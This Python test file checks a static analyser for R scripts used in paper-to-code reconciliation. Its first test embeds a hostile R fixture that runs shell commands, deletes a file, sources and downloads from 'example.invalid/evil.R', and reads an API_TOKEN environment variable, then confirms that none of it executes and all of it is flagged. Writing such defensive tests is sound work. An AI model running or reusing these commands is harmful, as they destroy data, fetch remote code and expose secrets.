"""Tests for zero-execution R static analysis, runtime specs, and reconciliation integration."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from scientist_bot.adapters.r_analyzer import (
    analyze_r_file,
    analyze_r_source,
    build_r_dependency_manifest,
    build_r_runtime_spec,
)
from scientist_bot.analysis.reconciliation import (
    build_reconciliation_knowledge_graph,
    reconcile_paper_and_repo,
)
from scientist_bot.analysis.repo_intelligence import analyze_repository_directory
from scientist_bot.cli import main as cli_main
from scientist_bot.core.hashing import sha256_bytes
from scientist_bot.schemas.evidence import PaperEvidence, ScientificRequirement, TargetContract
from scientist_bot.schemas.paper import PaperElement, PaperParseMetadata, StructuredPaper


def test_malicious_r_payload_is_never_executed(tmp_path: Path) -> None:
    """Malicious R code with system/unlink/source/eval/install must remain completely inert."""
    marker = tmp_path / "pwned.txt"
    victim = tmp_path / "keep_me.txt"
    victim.write_text("safe", encoding="utf-8")

    malicious_r = f"""
    system("touch {marker}")
    system2("echo", args = c("nope"))
    shell("dir")
    con <- pipe("uname -a")
    unlink("{victim}")
    file.remove("{victim}")
    source("https://example.invalid/evil.R")
    eval(parse(text = "1+1"))
    install.packages(c("glmnet", "fakePkg"))
    download.file("https://example.invalid/data.csv", "data.csv")
    secret <- Sys.getenv("API_TOKEN")
    evil_fn <- function(x) {{
        system(x)
    }}
    """
    r_file = tmp_path / "evil.R"
    r_file.write_text(malicious_r, encoding="utf-8")

    report = analyze_r_file(r_file)
    assert not marker.exists()
    assert victim.exists()
    assert victim.read_text(encoding="utf-8") == "safe"
    assert report.parser_mode == "r_lexical_static_v1"
    assert report.is_complete is True

    risk_titles = " ".join(s.title for s in report.security_risks)
    for callee in (
        "system()",
        "system2()",
        "shell()",
        "pipe()",
        "unlink()",
        "file.remove()",
        "source()",
        "eval()",
        "parse()",
        "install.packages()",
        "download.file()",
        "Sys.getenv()",
    ):
        assert callee in risk_titles
    assert len(report.install_calls) == 1
    assert len(report.network_calls) >= 2
    assert len(report.env_var_refs) == 1
    assert {fn.name for fn in report.functions} == {"evil_fn"}


def test_malformed_r_source_reports_incomplete() -> None:
    unclosed = 'x <- "unterminated string\n'
    report1 = analyze_r_source(unclosed, source_path="broken_str.R")
    assert report1.is_complete is False
    assert any("Unclosed string" in e for e in report1.errors)

    unbalanced = "foo <- function(a) {\n    y <- (1 + 2\n"
    report2 = analyze_r_source(unbalanced, source_path="broken_delim.R")
    assert report2.is_complete is False
    assert any("Unbalanced '{'" in e for e in report2.errors)
    assert any("Unbalanced '('" in e for e in report2.errors)


def test_r_analyzer_rejects_symlink_and_oversized_file(tmp_path: Path) -> None:
    real = tmp_path / "real.R"
    real.write_text("x <- 1\n", encoding="utf-8")
    link = tmp_path / "link.R"
    link.symlink_to(real)

    with pytest.raises(ValueError, match="symlink"):
        analyze_r_file(link)

    big = tmp_path / "big.R"
    big.write_text("x <- 1\n" * 500, encoding="utf-8")
    with pytest.raises(ValueError, match="max_bytes"):
        analyze_r_file(big, max_bytes=100)


def test_r_analyzer_never_emits_confirmed_consumed() -> None:
    src = """
    seed_val <- 42
    set.seed(seed_val)
    unused_param <- 0.99
    """
    report = analyze_r_source(src, source_path="model.R")
    states = {s.evidence_state for s in report.extracted_settings}
    assert "confirmed_consumed" not in states
    by_key = {s.key: s for s in report.extracted_settings}
    assert by_key["seed_val"].evidence_state == "referenced"
    assert by_key["unused_param"].evidence_state == "declared"


def test_synthetic_case_a_patterns_detected() -> None:
    """Detect all 7 Case A methodological/reproducibility patterns on a synthetic R script."""
    synthetic_r = """
    set.seed(42)
    needed <- c("glmnet", "pROC", "rsample")
    install.packages(setdiff(needed, rownames(installed.packages())))
    library(glmnet)
    ROOT <- "C:/Users/example/OneDrive/Desktop/Study"
    df <- read.csv(file.path(ROOT, "data.csv"))
    eval_binary <- function(y, prob, threshold = 0.5) {
        y_hat <- ifelse(prob >= threshold, 1, 0)
        mean((y - prob)^2)
    }
    best_threshold_youden <- function(y, prob) {
        0.5
    }
    fit <- cv.glmnet(x_train, y_train, alpha = 0.5, nfolds = 10, standardize = FALSE)
    fit2 <- cv.glmnet(x_train, y_train, alpha = 1.0, nfolds = 10, standardize = FALSE)
    thr_enet <- best_threshold_youden(y_test, p_enet)
    pi_star <- 0.70
    stable <- freq >= pi_star
    write.csv(out, file.path(ROOT, "results.csv"))
    """
    report = analyze_r_source(synthetic_r, source_path="synthetic_case_a.R")
    categories = {f.category for f in report.methodology_findings}
    assert "test_set_threshold_leakage" in categories
    assert "missing_shared_foldid" in categories
    assert "random_seed_setting" in categories
    assert "stability_threshold_boundary" in categories
    assert "hardcoded_local_path" in categories
    assert "auto_package_install" in categories
    assert "unpinned_package_versions" in categories
    # eval_binary classification `prob >= threshold` must NOT trigger stability finding.
    stab_lines = [
        f.line_locator
        for f in report.methodology_findings
        if f.category == "stability_threshold_boundary"
    ]
    assert len(stab_lines) == 1
    assert "L19" in stab_lines[0]
    assert any(c.callee == "read.csv" for c in report.dataset_loaders)
    assert any(c.callee == "write.csv" for c in report.output_artifacts)


def test_r_dependency_manifest_and_runtime_spec_never_guess_versions() -> None:
    report = analyze_r_source(
        'needed <- c("glmnet", "pROC")\nlibrary(glmnet)\n', source_path="fit.R"
    )
    manifest = build_r_dependency_manifest(report)
    assert manifest.has_verified_lockfile is False
    assert set(manifest.unresolved_packages) == {"glmnet", "pROC"}
    assert all(p.resolved_version is None for p in manifest.packages)
    assert all(p.version_source == "unresolved" for p in manifest.packages)

    spec = build_r_runtime_spec(
        report,
        desired_r_version="4.5.0",
        desired_version_source="paper:methods",
        detect_local_r=False,
    )
    assert spec.desired_r_version == "4.5.0"
    assert spec.detected_r_version is None
    assert spec.ready_for_execution is False
    assert any("R / Rscript" in b for b in spec.blockers)
    assert any("unresolved" in b for b in spec.blockers)


def test_r_repo_intelligence_reconciliation_and_kg(tmp_path: Path) -> None:
    repo = tmp_path / "r_repo"
    repo.mkdir()
    r_code = (
        "library(glmnet)\n"
        "set.seed(42)\n"
        "pi_star <- 0.7\n"
        "raw <- read.csv('study.csv')\n"
        "eval_brier <- function(y, p) { mean((y - p)^2) }\n"
    )
    (repo / "analysis.R").write_text(r_code, encoding="utf-8")

    pdf_bytes = b"%PDF-1.4 synthetic test bytes for r integration"
    pdf_path = tmp_path / "paper.pdf"
    pdf_path.write_bytes(pdf_bytes)
    pdf_sha = sha256_bytes(pdf_bytes)

    paper = StructuredPaper(
        source_path=str(pdf_path),
        source_sha256=pdf_sha,
        title="Synthetic R Study",
        metadata=PaperParseMetadata(
            parser_name="test",
            page_count=1,
            element_count=1,
            table_count=0,
            figure_count=0,
            character_count=40,
            extracted_at_utc="2026-12-31T00:00:00+00:00",
            is_complete=True,
            is_synthetic=False,
        ),
        elements=[
            PaperElement(
                element_id="el_1",
                element_type="paragraph",
                page_number=1,
                text="Stability cutoff pi_star was set to 0.7.",
                locator="page:1:el:el_1",
            )
        ],
    )
    target = TargetContract(
        status="ready",
        selected_experiment="Synthetic R Brier",
        contribution="Static R reconciliation test.",
        metric_name="brier",
        metric_value="0.012",
        metric_definition="mean((y - p)^2)",
        aggregation="single_test_split",
        tolerance=0.001,
        result_location="page:1:el:el_1",
        selection_reason="Verify R static reconciliation and KG integration.",
        is_synthetic=False,
        run_kind="real_reproduction",
        requirements=[
            ScientificRequirement(
                id="req_pi",
                category="threshold",
                name="pi_star",
                value="0.7",
                evidence=PaperEvidence(
                    source_sha256=pdf_sha,
                    quote="Stability cutoff pi_star was set to 0.7.",
                    locator="page:1:el:el_1",
                    verified=False,
                ),
            )
        ],
    )

    repo_report = analyze_repository_directory(repo, run_id="r-recon-test")
    assert "analysis.R" in repo_report.experiment_scripts
    assert any(s.parser_type == "r_static" for s in repo_report.extracted_settings)
    assert any(d.name == "glmnet" for d in repo_report.dependency_declarations)
    assert any(ds.name == "read.csv" for ds in repo_report.dataset_loaders)
    assert any(m.name == "eval_brier" for m in repo_report.metric_definitions)

    _, recon = reconcile_paper_and_repo(
        run_id="r-recon-test",
        target=target,
        target_sha256=sha256_bytes(b"target"),
        repo_report=repo_report,
        paper=paper,
        original_pdf_path=pdf_path,
    )
    assert recon.paper_verified_count == 1
    # Static R matching value is only 'declared'/'referenced', NEVER 'confirmed_consumed'.
    req_item = next(i for i in recon.items if i.setting_name == "pi_star")
    assert req_item.resolution_status == "needs_review"

    kg = build_reconciliation_knowledge_graph(
        graph_id="kg-r-test",
        target=target,
        target_sha256=sha256_bytes(b"target"),
        repo_report=repo_report,
        recon_report=recon,
    )
    node_types = {n.node_type for n in kg.nodes}
    assert {"paper", "experiment", "software", "dataset", "metric", "configuration"} <= node_types


def test_cli_inspect_r_json(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    script = tmp_path / "demo.R"
    script.write_text("set.seed(7)\nlibrary(glmnet)\n", encoding="utf-8")
    code = cli_main(["inspect-r", str(script), "--desired-r-version", "4.5.0", "--json"])
    assert code == 0
    payload = json.loads(capsys.readouterr().out)
    assert payload["runtime_spec"]["desired_r_version"] == "4.5.0"
    assert payload["analysis"]["parser_mode"] == "r_lexical_static_v1"


def test_r_analyzer_rejects_invalid_utf8(tmp_path: Path) -> None:
    bad = tmp_path / "bad_encoding.R"
    bad.write_bytes(b"x <- '\xff\xfe'\n")
    with pytest.raises(ValueError, match="invalid UTF-8"):
        analyze_r_file(bad)
